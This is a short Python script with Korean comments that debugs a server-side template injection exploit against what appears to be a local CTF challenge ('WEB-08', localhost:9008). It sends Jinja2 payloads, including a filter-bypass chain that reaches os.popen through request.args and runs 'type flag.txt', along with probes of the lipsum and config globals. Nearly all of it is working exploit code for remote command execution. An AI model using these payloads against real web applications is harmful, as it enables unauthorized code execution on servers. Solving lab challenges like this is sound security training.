"""WEB-08 SSTI 디버그"""
import urllib.request, urllib.parse

def post(url, name):
    data = urllib.parse.urlencode({'name': name}).encode()
    req = urllib.request.Request(url, data=data,
                                 headers={'Content-Type': 'application/x-www-form-urlencoded'})
    try:
        r = urllib.request.urlopen(req)
        html = r.read().decode()
        # result div 추출
        import re
        m = re.search(r'class="result">(.*?)</div>', html, re.DOTALL)
        return m.group(1).strip() if m else html[:500]
    except Exception as e:
        return f'오류: {e}'

base = 'http://localhost:9008/'

# 1. 기본 SSTI 확인
print('1. SSTI 기본:', post(base, '{{7*7}}'))

# 2. config 접근
print('2. config:', post(base + '?cl=__class__', '{{config|attr(request.args["cl"])}}'))

# 3. 전체 체인 시도
url = base + '?cl=__class__&in=__init__&gl=__globals__&gi=__getitem__&o=os&p=popen&r=read'
payload = '{{config|attr(request.args["cl"])|attr(request.args["in"])|attr(request.args["gl"])|attr(request.args["gi"])(request.args["o"])|attr(request.args["p"])("type flag.txt")|attr(request.args["r"])()}}'
print('3. full chain:', post(url, payload))

# 4. lipsum globals 확인
url2 = base + '?g=__globals__'
payload2 = '{{lipsum|attr(request.args["g"])|list|truncate(200)}}'
print('4. lipsum globals keys:', post(url2, payload2))

# 5. config globals os 여부
url3 = base + '?cl=__class__&in=__init__&gl=__globals__'
payload3 = '{{"os" in (config|attr(request.args["cl"])|attr(request.args["in"])|attr(request.args["gl"]))}}'
print('5. config globals has os:', post(url3, payload3))
